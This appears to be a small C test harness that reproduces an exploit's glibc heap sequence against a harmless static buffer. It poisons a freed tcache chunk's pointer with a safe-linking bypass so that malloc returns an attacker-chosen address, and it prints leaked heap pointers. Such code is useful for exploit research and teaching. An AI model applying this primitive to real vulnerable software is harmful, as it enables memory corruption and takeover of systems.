/* Mirror the exploit's heap choreography, with a harmless aligned target. */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

static char dummy[0x100] __attribute__((aligned(16)));

int main(void)
{
    void *A = malloc(0x4F0); void *Q = malloc(0x20); void *S = malloc(0x20);
    void *R = malloc(0x20);  void *G = malloc(0x4F0); void *H = malloc(0x20);
    memset(A, 'A', 0x10);
    free(A); free(G);
    printf("A=%p G=%p A->bk=%p\n", A, G, *(void **) ((char *) A + 8));
    free(S); free(R);
    *(uint64_t *) R = (uint64_t) dummy ^ ((uint64_t) R >> 12);
    void *x = malloc(0x20);
    void *y = malloc(0x20);
    printf("x=%p (==R %d)  y=%p (==dummy %d)\n", x, x == R, y, y == (void *) dummy);
    void *Z = malloc(0x2F0);
    printf("Z=%p  (==G %d, ==A %d)\n", Z, Z == G, Z == A);
    printf("A->fd=%p A->bk=%p\n", *(void **) A, *(void **) ((char *) A + 8));
    return 0;
}
